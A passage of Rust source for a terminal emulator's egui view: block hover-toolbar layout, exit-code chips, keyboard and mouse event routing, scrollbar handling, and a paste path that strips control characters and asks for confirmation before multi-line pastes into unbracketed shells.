fn grid_row_text(grid: &alacritty_terminal::Grid<alacritty_terminal::term::cell::Cell>, line: i32, history_top: i32) -> String {
    if line < history_top || line >= grid.screen_lines() as i32 {
        return String::new();
    }
    let row = &grid[GridLine(line)];
    let mut s = String::new();
    for c in 0..grid.columns() {
        let cell = &row[GridColumn(c)];
        if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
            continue;
        }
        s.push(if cell.c == '\0' { ' ' } else { cell.c });
    }
    s
}

/// Pure layout for the hover toolbar: pointer row (via `selection_point` —
/// the SAME mapping drag-select uses, including negative-y history rows) →
/// binary search for the block whose [line, end_bound) contains it → pill
/// geometry. None unless the pointer is inside the grid, no drag is running,
/// no mouse-mode app is consuming the mouse, and the block is COMPLETED (an
/// open block may be a live TUI — nothing may draw over it).
#[allow(clippy::too_many_arguments)]
fn hovered_block_layout(
    painter: &egui::Painter,
    backend: &TermBackend,
    blocks: &BlockViewCtx<'_>,
    grid_rect: Rect,
    content_rect: Rect,
    pointer: Option<Pos2>,
    dragging: bool,
    pin: Option<(u64, Rect)>,
) -> Option<HoveredBlock> {
    if dragging || backend.mode().intersects(TermMode::MOUSE_MODE) {
        return None;
    }
    let pos = pointer?;
    if !grid_rect.contains(pos) {
        return None;
    }
    let feed = backend.block_feed.as_ref()?;
    // A pointer ON last frame's toolbar keeps that toolbar's block: the
    // 24px pill overhangs a one-row block into the next block's rows, and
    // resolving by row there teleported the toolbar to the next block the
    // moment the pointer reached its lower buttons — unclickable.
    let pinned = pin
        .filter(|(_, r)| r.contains(pos))
        .and_then(|(off, _)| feed.anchors.binary_search_by_key(&off, |a| a.start_off).ok());
    let (idx, end_bound) = match pinned {
        Some(i) => {
            let a = feed.anchors[i];
            let end = failure_end_bound(a.end_line, feed.anchors.get(i + 1).map(|n| n.line))
                .unwrap_or(a.line + 1);
            (i, end)
        }
        None => {
            let rel = pos - content_rect.min;
            let row = backend.selection_point(rel.x, rel.y).line.0;
            let idx = feed.anchors.partition_point(|a| a.line <= row).checked_sub(1)?;
            let a = feed.anchors[idx];
            // A CLOSED block never claims an unbounded hover region: with the
            // bound unresolved, map hover to the command row ALONE
            // (`a.line + 1`), never the live cursor row (which would
            // over-extend the hover span on scroll).
            let end = failure_end_bound(a.end_line, feed.anchors.get(idx + 1).map(|n| n.line))
                .unwrap_or(a.line + 1);
            if row >= end && row != a.line {
                return None;
            }
            (idx, end)
        }
    };
    let a = feed.anchors[idx];
    let ri = blocks
        .recs
        .binary_search_by_key(&a.start_off, |r| r.start_off)
        .ok()?;
    let rec = &blocks.recs[ri];
    rec.end_off?; // open block: actions live in the panel only

    // Geometry: right-aligned pill riding just under the block's separator,
    // docking to the viewport top while the pointer is inside a long block
    // scrolled past its header (Warp's sticky-header affordance).
    let display_offset = backend.term.grid().display_offset() as i32;
    let cell_h = backend.size.cell_height;
    let sep_y = content_rect.min.y + cell_h * (a.line + display_offset) as f32;
    let h = TOOLBAR_H;
    let y = toolbar_top(sep_y, grid_rect);

    let exit_label = rec.exit.filter(|e| *e != 0).map(exit_label);
    let dur = fmt_duration(
        rec.ended_ms
            .unwrap_or(rec.started_ms)
            .saturating_sub(rec.started_ms),
    );
    let cap_width = |s: &str| {
        painter
            .layout_no_wrap(s.to_owned(), FontId::proportional(11.0), TEXT_SECONDARY)
            .size()
            .x
    };
    let exit_w = exit_label
        .as_ref()
        .map_or(0.0, |l| cap_width(l) + TOOLBAR_EXIT_GAP);
    const BTN: f32 = 18.0;
    const GAP: f32 = 4.0;
    let fixed_w = 10.0 + exit_w + 8.0 + 4.0 * BTN + 3.0 * GAP + 8.0;
    let mut caption = match rec.cwd.as_ref() {
        Some(p) => format!(
            "{dur} · {}",
            super::middle_ellipsize(&p.to_string_lossy(), 28)
        ),
        None => dur.clone(),
    };
    let mut cap_w = cap_width(&caption);
    // Narrow pane: drop the cwd before the pill outgrows the grid and clips
    // its own left edge (the duration stays; the buttons always fit first).
    if fixed_w + cap_w > grid_rect.width() - 16.0 && caption != dur {
        caption = dur;
        cap_w = cap_width(&caption);
    }
    let w = fixed_w + cap_w;
    let right = grid_rect.max.x - 12.0;
    let toolbar = Rect::from_min_max(Pos2::new(right - w, y), Pos2::new(right, y + h));
    let kinds = [
        BlockBtn::CopyCmd,
        BlockBtn::CopyOutput,
        BlockBtn::Rerun,
        BlockBtn::Jump,
    ];
    let mut btns = [(Rect::NOTHING, BlockBtn::CopyCmd); 4];
    for (i, k) in kinds.into_iter().enumerate() {
        let x = toolbar.max.x - 8.0 - (4 - i) as f32 * BTN - (3 - i) as f32 * GAP;
        let r = Rect::from_min_size(
            Pos2::new(x, toolbar.center().y - BTN / 2.0),
            Vec2::splat(BTN),
        );
        btns[i] = (r, k);
    }
    Some(HoveredBlock {
        start_off: a.start_off,
        line: a.line,
        end_bound,
        toolbar,
        btns,
        rerun_enabled: blocks.can_rerun,
        caption,
        exit_label,
    })
}

/// Block hover toolbar height.
const TOOLBAR_H: f32 = 24.0;
/// Space between the toolbar's DANGER "exit N" and its caption.
const TOOLBAR_EXIT_GAP: f32 = 8.0;

/// Toolbar top: just under the block's top edge, docked to the viewport top
/// while the block's header is scrolled away (sticky header), and kept
/// whole at the BOTTOM too — a block whose command row is the last visible
/// row used to hang its toolbar half outside the view (clipped pill, half
/// a row of buttons). Bottom wins only when the view is shorter than the
/// toolbar itself (there is no whole placement then).
fn toolbar_top(sep_y: f32, grid_rect: Rect) -> f32 {
    (sep_y + 4.0)
        .min(grid_rect.max.y - TOOLBAR_H - 4.0)
        .max(grid_rect.min.y + 4.0)
}

/// Exit-chip height.
const CHIP_H: f32 = 15.0;
/// Gap between the exit chip's right edge and the grid's right edge.
const CHIP_RIGHT: f32 = 12.0;

/// Cells of air between a failed command's last glyph and its exit chip.
const CHIP_GAP_CELLS: f32 = 2.0;

/// Exit chip geometry: vertically CENTRED on the failed block's command row
/// (`row_top` .. `row_top + cell_h`; centred on the row's TOP edge it
/// straddled the previous block's last output row, so "exit 1" read as
/// belonging to the command above it), and placed BESIDE the command —
/// `CHIP_GAP_CELLS` after `text_end`, the x where the row's text ends. The
/// chip used to be pinned to the grid's right edge, ~1000px from a short
/// command on a wide window, so the eye never joined them (r3 judges). A
/// command that runs too close to the edge for the chip to fit after it
/// falls back to the right edge (never over the text, never clipped).
fn exit_chip_rect(
    grid_rect: Rect,
    row_top: f32,
    cell_h: f32,
    text_w: f32,
    text_end: f32,
    cell_w: f32,
) -> Rect {
    let cy = row_top + cell_h / 2.0;
    let w = text_w + 12.0;
    let right_most = grid_rect.max.x - CHIP_RIGHT;
    let beside = text_end.max(grid_rect.min.x) + CHIP_GAP_CELLS * cell_w;
    let left = if beside + w <= right_most { beside } else { right_most - w };
    Rect::from_min_max(
        Pos2::new(left, cy - CHIP_H / 2.0),
        Pos2::new(left + w, cy + CHIP_H / 2.0),
    )
}

/// The exit vocabulary every surface shares (the dashboard card, the
/// Blocks panel, the history popup): `✕ code`. The main view has the room
/// for any code, so it never caps a wide one (NTSTATUS, Ctrl+C) to a bare ✕.
fn exit_label(code: i64) -> String {
    format!("\u{2715} {code}")
}

#[allow(clippy::too_many_arguments)]
fn process_input(
    response: &Response,
    backend: &mut TermBackend,
    bindings: &BindingsLayout,
    vs: &mut ViewState,
    out: &mut TermViewOutput,
    content_rect: Rect,
    grid_rect: Rect,
    url_regex: &mut RegexSearch,
    chrome: Option<&HoveredBlock>,
    blocks: Option<&BlockViewCtx<'_>>,
    opts: &ViewOpts,
    cover_line: Option<i32>,
) {
    let ctx = &response.ctx;
    let hovered = response.hovered();
    let has_focus = response.has_focus();
    // A pointer gesture this widget owns (drag-select, thumb drag, a
    // consumed press awaiting its release) keeps its events flowing even
    // when the pointer has left the grid and the composer holds focus —
    // each arm below is still gated on its own latch.
    let pointer_latched = vs.dragging
        || vs.scrollbar_drag.is_some()
        || vs.pill_press
        || vs.toolbar_press.is_some()
        || vs.link_press
        || vs.rclick_forward
        || vs.mclick_forward;
    if !has_focus && !hovered && !pointer_latched {
        return;
    }

    let modifiers = ctx.input(|i| i.modifiers);
    let events = ctx.input(|i| i.events.clone());
    let mode = backend.mode();

    for event in events {
        match event {
            // ── keyboard ────────────────────────────────────────────────
            // Pure-Alt text duplicates the Key-event chord: egui suppresses
            // text under Ctrl but not Alt, and the Key path already encodes
            // Alt combos (ESC prefix / win32 record). Ctrl+Alt text must
            // pass through untouched — Windows reports AltGr as Ctrl+Alt, so
            // dropping it would swallow AltGr characters on non-US layouts.
            egui::Event::Text(text)
                if has_focus && !(modifiers.alt && !(modifiers.ctrl || modifiers.command)) =>
            {
                // Skip text that a key binding already handled.
                let handled_by_binding = Key::from_name(&text).is_some_and(|key| {
                    bindings.get_action(InputKind::KeyCode(key), modifiers, mode)
                        != BindingAction::Ignore
                });
                if !handled_by_binding {
                    write_and_pin(backend, out, text.as_bytes());
                }
            }
            egui::Event::Key {
                key,
                pressed: true,
                modifiers: key_mods,
                ..
            } if has_focus => {
                // The chord is the modifier state AT THIS KEY EVENT, never
                // the frame-end state: a Ctrl+D pressed and let go inside
                // one frame (a busy frame streaming output) arrived with
                // Ctrl already released and was dropped; Enter typed just
                // before Ctrl went down encoded as Ctrl+Enter.
                let modifiers = key_mods;
                // Shift+PageUp/Down page the local viewport (xterm/alacritty
                // convention); full-screen apps get the sequence instead.
                if modifiers.shift_only()
                    && matches!(key, Key::PageUp | Key::PageDown)
                    && !mode.contains(TermMode::ALT_SCREEN)
                {
                    let rows = backend.size.rows as i32;
                    backend.scroll(if key == Key::PageUp { rows } else { -rows }, &mut out.write);
                    continue;
                }
                if backend.win32_input {
                    // conhost negotiated win32-input-mode: ship the real key
                    // event (down+up) — every chord lands exactly as it
                    // would from Windows Terminal. Unchorded printables stay
                    // with their Text events (encode_key returns None).
                    if let Some(seq) = crate::win32_input::encode_key(key, modifiers) {
                        write_and_pin(backend, out, &seq);
                    }
                    continue;
                }
                match bindings.get_action(InputKind::KeyCode(key), modifiers, mode) {
                    BindingAction::Char(c) => {
                        let mut buf = [0u8; 4];
                        write_and_pin(backend, out, c.encode_utf8(&mut buf).as_bytes());
                    }
                    BindingAction::Esc(seq) => {
                        write_and_pin(backend, out, seq.as_bytes());
                    }
                    BindingAction::Copy => copy_selection(ctx, backend),
                    BindingAction::Ignore => {
                        if let Some(seq) = super::bindings::vt_fallback(key, modifiers) {
                            write_and_pin(backend, out, &seq);
                        }
                    }
                    _ => {}
                }
            }
            // R4-F2, all three synthesized-clipboard arms: egui-winit builds
            // Copy/Cut/Paste from the Ctrl+C/X/V chord WITHOUT excluding
            // Alt, and swallows the KeyEvent's composed text. Windows
            // reports AltGr as Ctrl+Alt, so on layouts where AltGr+C/X/V
            // types a character (Polish ć = AltGr+C, Hungarian @ = AltGr+V)
            // the synthesized event would send a spurious interrupt / CAN /
            // clipboard paste. Drop it instead — never harm the session.
            // (The composed character was consumed upstream; recovering it
            // needs a ToUnicode layout query — a possible follow-up.) Plain
            // Ctrl+C/X/V and the Shift/Insert/Delete synthesis carry no Alt
            // and are unaffected.
            egui::Event::Copy if has_focus => {
                if altgr_synthesized(modifiers) {
                    // AltGr+C — not a copy chord; above all, never interrupt.
                } else if ctrl_c_is_copy(backend) {
                    // Plain Ctrl+C with a live selection copies it…
                    copy_selection(ctx, backend);
                } else {
                    // …and interrupts otherwise (as the real key event when
                    // win32-input-mode is on — Windows Terminal's path).
                    interrupt_chord(backend, out, Key::C, 0x03);
                }
            }
            egui::Event::Paste(text) if has_focus => {
                if !altgr_synthesized(modifiers) {
                    paste(backend, out, &text, opts.paste_warn);
                }
            }
            egui::Event::Cut if has_focus => {
                // Ctrl+X (and Shift+Delete, which egui folds into Cut).
                if !altgr_synthesized(modifiers) {
                    interrupt_chord(backend, out, Key::X, 0x18);
                }
            }
            egui::Event::Ime(egui::ImeEvent::Commit(text)) if has_focus => {
                write_and_pin(backend, out, text.as_bytes());
            }

            // ── mouse ───────────────────────────────────────────────────
            egui::Event::MouseWheel {
                unit,
                delta,
                modifiers: wheel_mods,
                ..
            } if hovered => {
                // QOL §6.3: Ctrl+wheel is the font-zoom gesture (mod.rs) —
                // without this guard the same event ALSO scrolled the grid
                // (or shipped arrow keys under ALTERNATE_SCROLL+alt-screen).
                // The event carries its own modifiers — never re-read ctx
                // state for it.
                if wheel_wants_zoom(wheel_mods) {
                    continue;
                }
                let lines = match unit {
                    // Fractional line deltas (smooth-scroll drivers send
                    // ±0.5 and smaller) accumulate like point deltas — a
                    // bare `as i32` dropped them, so such wheels felt dead.
                    MouseWheelUnit::Line => wheel_lines(&mut vs.line_accum, delta.y, 1.0),
                    MouseWheelUnit::Point => wheel_lines(
                        &mut vs.scroll_accum,
                        delta.y,
                        backend.size.cell_height.max(1.0),
                    ),
                    MouseWheelUnit::Page => delta.y * backend.size.rows as f32,
                };
                if lines != 0.0 {
                    // Routed per wheel_route (term_backend): MOUSE_MODE apps
                    // (claude keeps ?1003h on) get xterm wheel events at the
                    // hovered cell; hookless full-screen TUIs keep the
                    // alternate-scroll arrow fallback; everything else
                    // scrolls Pulse's local scrollback. The wheel event
                    // carries no position — resolve the live hover pos, fall
                    // back to the last motion-tracked cell.
                    let at = ctx
                        .pointer_hover_pos()
                        .map(|p| {
                            let rel = p - content_rect.min;
                            backend.selection_point(rel.x, rel.y)
                        })
                        .unwrap_or(vs.mouse_grid);
                    backend.wheel(lines as i32, wheel_mods, at, &mut out.write);
                }
            }
            egui::Event::PointerButton {
                button: PointerButton::Primary,
                pressed,
                pos,
                modifiers: click_mods,
                ..
            } if hovered
                || vs.dragging
                || vs.scrollbar_drag.is_some()
                || vs.pill_press =>
            {
                // Block-toolbar clicks (P2): a press that BEGINS inside the
                // pill is consumed — it must never start a selection (chrome
                // is already suppressed under MOUSE_MODE, so mouse-report
                // can't fire here). A drag that merely enters the pill keeps
                // selecting: only the press decides.
                if pressed {
                    if chrome.is_some_and(|c| c.toolbar.contains(pos)) {
                        vs.toolbar_press = Some(pos);
                        out.chrome_click = true;
                        continue;
                    }
                    // Scrollbar lane (UX MEDIUM-7): a press on the thumb
                    // starts a drag-to-scroll; a press in the lane off-thumb
                    // jumps the thumb there and keeps dragging. Consumed like
                    // toolbar presses — never a selection, never a mouse
                    // report. Local-scrollback navigation only (alt-screen
                    // apps own their own scrolling).
                    if !mode.contains(TermMode::ALT_SCREEN) && scrollbar_hit(backend, grid_rect, pos) {
                        if let Some(geom) = ScrollbarGeom::compute(backend, grid_rect) {
                            let off = backend.term.grid().display_offset();
                            let thumb = geom.thumb(grid_rect, off, THUMB_W_HOT);
                            let grab = if thumb.y_range().contains(pos.y) {
                                pos.y - thumb.min.y
                            } else {
                                // Jump: center the thumb on the click.
                                let g = geom.thumb_h / 2.0;
                                backend
                                    .set_display_offset(geom.offset_for_thumb_top(pos.y - g));
                                g
                            };
                            vs.scrollbar_drag = Some(grab);
                            out.chrome_click = true;
                            continue;
                        }
                    }
                    // Jump-to-bottom pill (LOW-10): consume the press so it
                    // can't clear a selection or fire a mouse report.
                    if backend.term.grid().display_offset() > 0
                        && jump_pill_rect(grid_rect).contains(pos)
                    {
                        vs.pill_press = true;
                        out.chrome_click = true;
                        continue;
                    }
                } else if vs.scrollbar_drag.take().is_some() {
                    out.chrome_click = true;
                    continue; // release ends the thumb drag, consumed
                } else if std::mem::take(&mut vs.pill_press) {
                    out.chrome_click = true;
                    if jump_pill_rect(grid_rect).contains(pos) {
                        backend.scroll_to_bottom();
                    }
                    continue;
                } else if let Some(press) = vs.toolbar_press.take() {
                    out.chrome_click = true;
                    if let Some(c) = chrome {
                        for (bi, (rect, btn)) in c.btns.iter().enumerate() {
                            // Press AND release on the same button: a press
                            // on the caption (or another button) dragged
                            // onto Run again used to fire it.
                            if !rect.contains(pos) || !rect.contains(press) {
                                continue;
                            }
                            if matches!(btn, BlockBtn::CopyCmd | BlockBtn::CopyOutput) {
                                vs.copied = Some((bi as u8, ctx.input(|i| i.time)));
                            }
                            match btn {
                                BlockBtn::CopyCmd => {
                                    if let Some(cmd) = blocks.and_then(|b| {
                                        b.recs
                                            .binary_search_by_key(&c.start_off, |r| r.start_off)
                                            .ok()
                                            .map(|i| b.recs[i].cmd.clone())
                                    }) {
                                        ctx.copy_text(cmd);
                                    }
                                }
                                BlockBtn::CopyOutput => {
                                    out.block = Some(BlockAction::CopyOutput(c.start_off));
                                }
                                BlockBtn::Rerun => {
                                    if c.rerun_enabled {
                                        out.block = Some(BlockAction::Rerun(c.start_off));
                                    }
                                }
                                BlockBtn::Jump => {
                                    backend.jump_to_line(c.line);
                                    backend.jump_flash =
                                        Some((c.start_off, std::time::Instant::now()));
                                }
                            }
                            break;
                        }
                    }
                    continue;
                }
                let rel = pos - content_rect.min;
                vs.mouse_grid = backend.selection_point(rel.x, rel.y);
                // Ctrl+click on a resolved, uncovered link OPENS it (QOL
                // §6.5) — checked BEFORE mouse-report forwarding, because
                // the hover affordance (underline + PointingHand) ignores
                // MOUSE_MODE and so must the click that cashes it in.
                // claude's TUI keeps ?1003h any-event tracking on, which
                // used to swallow the Ctrl+click as an SGR report — the
                // "opening links no work" bug. Press AND release are
                // consumed; the open fires on release, re-resolved at the
                // release cell (a drag off the link, or Ctrl let go
                // mid-click, opens nothing).
                if pressed {
                    if click_mods.command_only()
                        && link_at(backend, vs.mouse_grid, url_regex, cover_line)
                    {
                        vs.link_press = true;
                        out.chrome_click = true;
                        continue;
                    }
                } else if std::mem::take(&mut vs.link_press) {
                    out.chrome_click = true;
                    if click_mods.command_only() {
                        open_link_at(backend, vs.mouse_grid, url_regex, cover_line);
                    }
                    continue;
                }
                // MOUSE-FIRST copy over MOUSE_MODE apps (the "no way to copy
                // text out of claude" fix): a plain press is NOT forwarded
                // at press time. A drag becomes a LOCAL selection — TC has
                // never forwarded drag MOTION anyway (the old LeftMove path
                // was gated on vs.dragging, which the forwarding branch
                // never set, so apps only ever saw a press…release pair
                // across different cells: nothing an app could act on) —
                // and only a zero-travel click still reaches the app, as a
                // press+release pair sent together at release time
                // (`defer_click`). Shift+drag stays the guaranteed local
                // path (WT convention, fully silent to the app); wheel and
                // right/middle forwarding are untouched.
                if pressed {
                    vs.deferred_click = defer_click(mode, click_mods.shift, vs.mouse_grid)
                        .map(|cell| (cell, pos, click_mods));
                    vs.dragging = true;
                    let now = ctx.input(|i| i.time);
                    let count = press_click_count(vs.last_press, now, pos);
                    vs.last_press = Some((now, pos, count));
                    // Counted at PRESS (egui reports double/triple only at
                    // release — the old press-time check never saw one, so
                    // double-click word / triple-click line selection never
                    // happened). Over a MOUSE_MODE app a plain press is the
                    // app's click (deferred_click): its double-click stays
                    // the app's too — Shift+double-click selects locally.
                    let ty = match (count, vs.deferred_click.is_some()) {
                        (2, false) => SelectionType::Semantic,
                        (3, false) => SelectionType::Lines,
                        _ => {
                            backend.clear_selection();
                            SelectionType::Simple
                        }
                    };
                    backend.start_selection(ty, rel.x, rel.y);
                    // Copy-on-select (§6.2), word/line commit edges: a
                    // double/triple click IS a completed selection.
                    if opts.copy_on_select
                        && ty != SelectionType::Simple
                        && backend.term.selection.as_ref().is_some_and(|s| !s.is_empty())
                    {
                        copy_selection(ctx, backend);
                    }
                } else {
                    vs.dragging = false;
                    let deferred = vs.deferred_click.take();
                    if let Some((cell, _, press_mods)) =
                        deferred.filter(|(_, at, _)| is_click_travel(*at, pos))
                    {
                        // A plain click under MOUSE_MODE: the app gets its
                        // click after all, press and release together at the
                        // press cell with the press modifiers. Decided by
                        // pointer TRAVEL, not by the selection: a pixel of
                        // hand jitter across a cell's midpoint turns the
                        // press's empty selection into a one-cell one, and
                        // the click used to be swallowed into a stray
                        // one-char selection (clicks in claude/htop/vim
                        // that "sometimes don't register"). That accidental
                        // selection is dropped, never copied.
                        backend.clear_selection();
                        backend.mouse_report(
                            MouseButton::Left,
                            press_mods,
                            cell,
                            true,
                            &mut out.write,
                        );
                        backend.mouse_report(
                            MouseButton::Left,
                            press_mods,
                            cell,
                            false,
                            &mut out.write,
                        );
                    } else if backend.term.selection.as_ref().is_some_and(|s| !s.is_empty()) {
                        // Copy-on-select (§6.2), drag-commit edge: the
                        // release ends the selection. A deferred click (a
                        // real drag) is dropped — the app never learns a
                        // local selection happened.
                        if opts.copy_on_select {
                            copy_selection(ctx, backend);
                        }
                    }
                    // A zero-travel click leaves an EMPTY Simple selection —
                    // never copied (no surprise clipboard clobber on plain
                    // clicks). Link opens are handled by the
                    // consume-at-press branch above — by the time
                    // selection-release runs, this release is never a link
                    // click.
                }
            }
            // QOL §3.4: right/middle buttons. Under MOUSE_MODE (no Shift
            // override, no live selection) both forward to the app as xterm
            // buttons 2/1 — press AND release. A live LOCAL selection flips
            // the right-click to the context menu (`rclick_forwards`), and
            // Shift always menus — the Shift-override convention stays ONE
            // rule app-wide. Outside MOUSE_MODE: right-click belongs to the
            // context menu (opened by the caller off this response — R2: no
            // paste-on-right-click) and a middle-click RELEASE pastes
            // (§6.1). Right-click never touches selection state (R4 — true
            // by construction: only Primary drives the selection machine).
            egui::Event::PointerButton {
                button: PointerButton::Secondary,
                pressed,
                pos,
                modifiers: click_mods,
            } if hovered || (vs.rclick_forward && !pressed) => {
                // (The release of a FORWARDED press is delivered even when
                // the pointer has drifted off the grid: the app saw the
                // press, and a lost release leaves it believing the button
                // is still held.)
                if pressed {
                    // With a live LOCAL selection the right-click is local
                    // even under MOUSE_MODE — it opens the context menu
                    // (Copy enabled) instead of forwarding, completing the
                    // mouse-only copy path over MOUSE_MODE apps: plain-drag
                    // select → right-click → Copy. No selection ⇒ the app
                    // keeps its right-click exactly as before. Latched at
                    // press so the release always matches the press's
                    // verdict (an app must never see a release for a press
                    // it never got, nor lose the release of one it did get
                    // when the selection changes in between).
                    let has_sel = backend
                        .term
                        .selection
                        .as_ref()
                        .is_some_and(|s| !s.is_empty());
                    vs.rclick_forward = rclick_forwards(mode, click_mods.shift, has_sel);
                }
                if vs.rclick_forward {
                    let rel = pos - content_rect.min;
                    backend.mouse_report(
                        MouseButton::Right,
                        click_mods,
                        backend.selection_point(rel.x, rel.y),
                        pressed,
                        &mut out.write,
                    );
                    out.rclick_forwarded = true;
                    if !pressed {
                        vs.rclick_forward = false;
                    }
                }
            }
            egui::Event::PointerButton {
                button: PointerButton::Middle,
                pressed,
                pos,
                modifiers: click_mods,
            } if hovered || (vs.mclick_forward && !pressed) => {
                // Forwarding is latched at press (like the right button):
                // the release follows the press's verdict even if Shift
                // changed or the pointer left the grid in between.
                if pressed {
                    vs.mclick_forward = mode.intersects(TermMode::MOUSE_MODE) && !click_mods.shift;
                }
                if vs.mclick_forward {
                    let rel = pos - content_rect.min;
                    backend.mouse_report(
                        MouseButton::Middle,
                        click_mods,
                        backend.selection_point(rel.x, rel.y),
                        pressed,
                        &mut out.write,
                    );
                    if !pressed {
                        vs.mclick_forward = false;
                    }
                } else if !pressed && !on_overlay_chrome(backend, grid_rect, chrome, pos) {
                    // (A middle-click on the toolbar / pill / scrollbar is a
                    // miss on chrome, never a paste into the shell.)
                    out.middle_paste = true;
                }
            }
            egui::Event::PointerMoved(pos) if vs.dragging || hovered || vs.scrollbar_drag.is_some() => {
                // Live thumb drag (UX MEDIUM-7): absolute mapping — the thumb
                // tracks the pointer even when it wanders out of the lane
                // (standard scrollbar feel); selection never sees the motion.
                if let Some(grab) = vs.scrollbar_drag {
                    if let Some(geom) = ScrollbarGeom::compute(backend, grid_rect) {
                        backend.set_display_offset(geom.offset_for_thumb_top(pos.y - grab));
                    }
                    continue;
                }
                let rel = pos - content_rect.min;
                vs.mouse_grid = backend.selection_point(rel.x, rel.y);
                if vs.dragging {
                    // Always the local selection: drag MOTION is never
                    // forwarded. (The old LeftMove branch could only ever
                    // fire for a press the app never received — the
                    // forwarding branch never set vs.dragging — e.g. Shift
                    // released mid-local-drag. With the deferred-click
                    // design a drag under MOUSE_MODE is BY DESIGN a local
                    // selection, so the branch is gone.)
                    backend.update_selection(rel.x, rel.y);
                }
            }
            _ => {}
        }
    }
}

/// Pointer travel (points) under which a press+release is a click, not a
/// drag — a hand's jitter, well under one cell.
const CLICK_SLOP: f32 = 4.0;

fn is_click_travel(press: Pos2, release: Pos2) -> bool {
    press.distance(release) <= CLICK_SLOP
}

/// Max gap between presses of one multi-click (seconds; Windows' default
/// double-click time is 0.5) and max pointer travel between them (points).
const MULTI_CLICK_S: f64 = 0.45;
const MULTI_CLICK_DIST: f32 = 6.0;

/// Press-side click counting: 1 = single, 2 = double (word), 3 = triple
/// (line); a fourth quick press starts over at 1.
fn press_click_count(prev: Option<(f64, Pos2, u8)>, now: f64, pos: Pos2) -> u8 {
    match prev {
        Some((t, p, n))
            if n < 3 && now - t <= MULTI_CLICK_S && p.distance(pos) <= MULTI_CLICK_DIST =>
        {
            n + 1
        }
        _ => 1,
    }
}

/// `pos` lands on floating chrome (block toolbar, jump pill, scrollbar
/// lane) — such a click is aimed at the chrome, never at the shell.
fn on_overlay_chrome(
    backend: &TermBackend,
    grid_rect: Rect,
    chrome: Option<&HoveredBlock>,
    pos: Pos2,
) -> bool {
    chrome.is_some_and(|c| c.toolbar.contains(pos))
        || (backend.term.grid().display_offset() > 0 && jump_pill_rect(grid_rect).contains(pos))
        || scrollbar_hit(backend, grid_rect, pos)
}

/// A press at `pos` belongs to the scrollbar: anywhere in the padding lane
/// the thumb lives in, or on the thumb itself in the lane's grid-side
/// slack. The slack (10pt — over a column of text) used to claim EVERY
/// press: selecting the last character or two of a full-width line jumped
/// the view somewhere into history instead. Off the thumb, a press there
/// is a press on text.
fn scrollbar_hit(backend: &TermBackend, grid_rect: Rect, pos: Pos2) -> bool {
    if !in_scrollbar_lane(grid_rect, pos) {
        return false;
    }
    let Some(geom) = ScrollbarGeom::compute(backend, grid_rect) else {
        return false;
    };
    pos.x >= grid_rect.max.x
        || geom
            .thumb(grid_rect, backend.term.grid().display_offset(), THUMB_W_HOT)
            .y_range()
            .contains(pos.y)
}

/// Typing jumps the viewport back to the live bottom, like every terminal.
fn write_and_pin(backend: &mut TermBackend, out: &mut TermViewOutput, bytes: &[u8]) {
    out.write.extend_from_slice(bytes);
    backend.scroll_to_bottom();
}

/// Send a Ctrl+`key` chord: as a win32 key-event pair when the session
/// negotiated win32-input-mode, else as the raw control byte.
fn interrupt_chord(backend: &mut TermBackend, out: &mut TermViewOutput, key: Key, byte: u8) {
    if backend.win32_input {
        if let Some(seq) = crate::win32_input::encode_key(key, egui::Modifiers::CTRL) {
            write_and_pin(backend, out, &seq);
            return;
        }
    }
    write_and_pin(backend, out, &[byte]);
}

fn paste(backend: &mut TermBackend, out: &mut TermViewOutput, text: &str, paste_warn: bool) {
    // QOL §5: the raw grid path is the accident class — a multi-line paste
    // into a non-bracketed shell (PS 5.1 never sets BRACKETED_PASTE)
    // executes every line instantly. When the gate trips, nothing is
    // written; the caller shows the ConfirmPaste modal (which re-encodes at
    // confirm time). Bracketed apps declared "I handle pastes atomically" —
    // never warned (the claude REPL is the heaviest daily flow, DO-NOT 8).
    let bracketed = backend.mode().contains(TermMode::BRACKETED_PASTE);
    if paste_needs_confirm(text, bracketed, paste_warn) {
        out.paste_pending = Some(text.to_string());
        return;
    }
    out.write.extend_from_slice(&paste_bytes(bracketed, text));
    backend.scroll_to_bottom();
}

/// Paste-semantics encoding, shared by the grid path and the App-level
/// routed pastes (drops, menu/middle-click paste, modal confirm) — the
/// bracketed decision is made AT SEND TIME by the caller.
pub(crate) fn paste_bytes(bracketed: bool, text: &str) -> Vec<u8> {
    // Strip controls FIRST (r2-F2): a payload containing a literal
    // `ESC[201~` would close the bracket early and execute the rest —
    // the confirm gate exempts the bracketed path, so this strip is the
    // only defense on the headline paste flow.
    let text = crate::strip::sanitize_paste(text);
    let sanitized = text.replace("\r\n", "\r").replace('\n', "\r");
    let mut out = Vec::with_capacity(sanitized.len() + 12);
    if bracketed {
        out.extend_from_slice(b"\x1b[200~");
        out.extend_from_slice(sanitized.as_bytes());
        out.extend_from_slice(b"\x1b[201~");
    } else {
        out.extend_from_slice(sanitized.as_bytes());
    }
    out
}

/// QOL §5.1 gate: warn only on the raw non-bracketed path, when the paste is
/// multi-line after sanitize (any `\r` runs a command instantly) or large
/// (5000 bytes — WT's precedent). `paste_warn` = Prefs opt-out.
pub(crate) fn paste_needs_confirm(text: &str, bracketed: bool, paste_warn: bool) -> bool {
    if !paste_warn || bracketed {
        return false;
    }
    let sanitized = text.replace("\r\n", "\r").replace('\n', "\r");
    sanitized.contains('\r') || sanitized.len() > 5000
}

/// Whole lines out of a fractional wheel stream (`unit` = delta per line).
/// The remainder carries over — but never across a direction reversal: a
/// leftover +0.7 used to swallow the first −0.5 tick of a touchpad turning
/// back (the reverse scroll felt stuck for a notch).
fn wheel_lines(accum: &mut f32, delta: f32, unit: f32) -> f32 {
    if delta != 0.0 && *accum != 0.0 && delta.signum() != accum.signum() {
        *accum = 0.0;
    }
    *accum += delta;
    let l = (*accum / unit).trunc();
    *accum -= l * unit;
    l
}

/// QOL §6.3: a command-modified wheel is the zoom gesture — the grid must
/// not also scroll (or ship arrow keys under ALTERNATE_SCROLL+alt-screen).
/// Exactly Ctrl (`command_only`), the same test the zoom handler in mod.rs
/// applies: Ctrl+Shift+wheel used to be skipped here as "zoom" while the
/// zoom handler ignored it too — the wheel event simply vanished.
fn wheel_wants_zoom(m: egui::Modifiers) -> bool {
    m.command_only()
}

/// The selection's text, when there is any to copy. A selection over only
/// blank (spacer-cover) rows synthesizes "" — that is nothing to copy.
fn copyable_selection(backend: &TermBackend) -> Option<String> {
    backend.selection_text().filter(|t| !t.is_empty())
}

fn copy_selection(ctx: &egui::Context, backend: &TermBackend) {
    if let Some(text) = copyable_selection(backend) {
        ctx.copy_text(text);
